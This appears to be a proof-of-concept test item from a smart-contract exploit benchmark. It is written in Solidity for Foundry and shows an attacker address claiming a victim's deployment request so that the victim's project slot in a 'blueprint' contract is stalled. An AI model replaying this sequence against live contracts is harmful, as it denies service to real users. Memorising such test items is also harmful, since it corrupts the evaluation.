// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract SimpleNFT_509_L04_r1 {
    mapping(uint256 => address) public ownerOf;

    function mint(address to, uint256 tokenId) external {
        ownerOf[tokenId] = to;
    }
}

contract Exploit_509_L04_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xB0B);
        address attacker = address(0xA11CE);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        SimpleNFT_509_L04_r1 nft = new SimpleNFT_509_L04_r1();
        nft.mint(victim, 1);
        blueprint.setNFTContractAddress(address(nft));

        string memory proposal = "base64Proposal";
        string memory serverURL = "https://server.example";

        bytes32 probeProject = keccak256("probe-project");
        bytes memory beforeData = abi.encodeWithSignature(
            "createProjectIDAndDeploymentRequest(bytes32,string,string)",
            probeProject,
            proposal,
            serverURL
        );

        vm.startPrank(victim);
        bool okBefore = _probe("deploymentRequest", address(blueprint), beforeData);
        vm.stopPrank();
        assertTrue(okBefore, "baseline deployment request failed");

        bytes32 projectId = keccak256("nft-agent-project");
        vm.prank(victim);
        bytes32 requestID = blueprint.createAgentWithNFT(
            projectId,
            proposal,
            dummyAddress,
            serverURL,
            1
        );

        vm.prank(attacker);
        bool accepted = blueprint.submitDeploymentRequest(projectId, requestID);
        assertTrue(accepted, "attacker worker could not pick up request");

        bytes memory afterData = abi.encodeWithSignature(
            "createProjectIDAndDeploymentRequest(bytes32,string,string)",
            projectId,
            proposal,
            serverURL
        );

        vm.startPrank(victim);
        bool okAfter = _probe("deploymentRequest", address(blueprint), afterData);
        vm.stopPrank();
        assertFalse(okAfter, "project deployment slot was not stalled");
    }
}
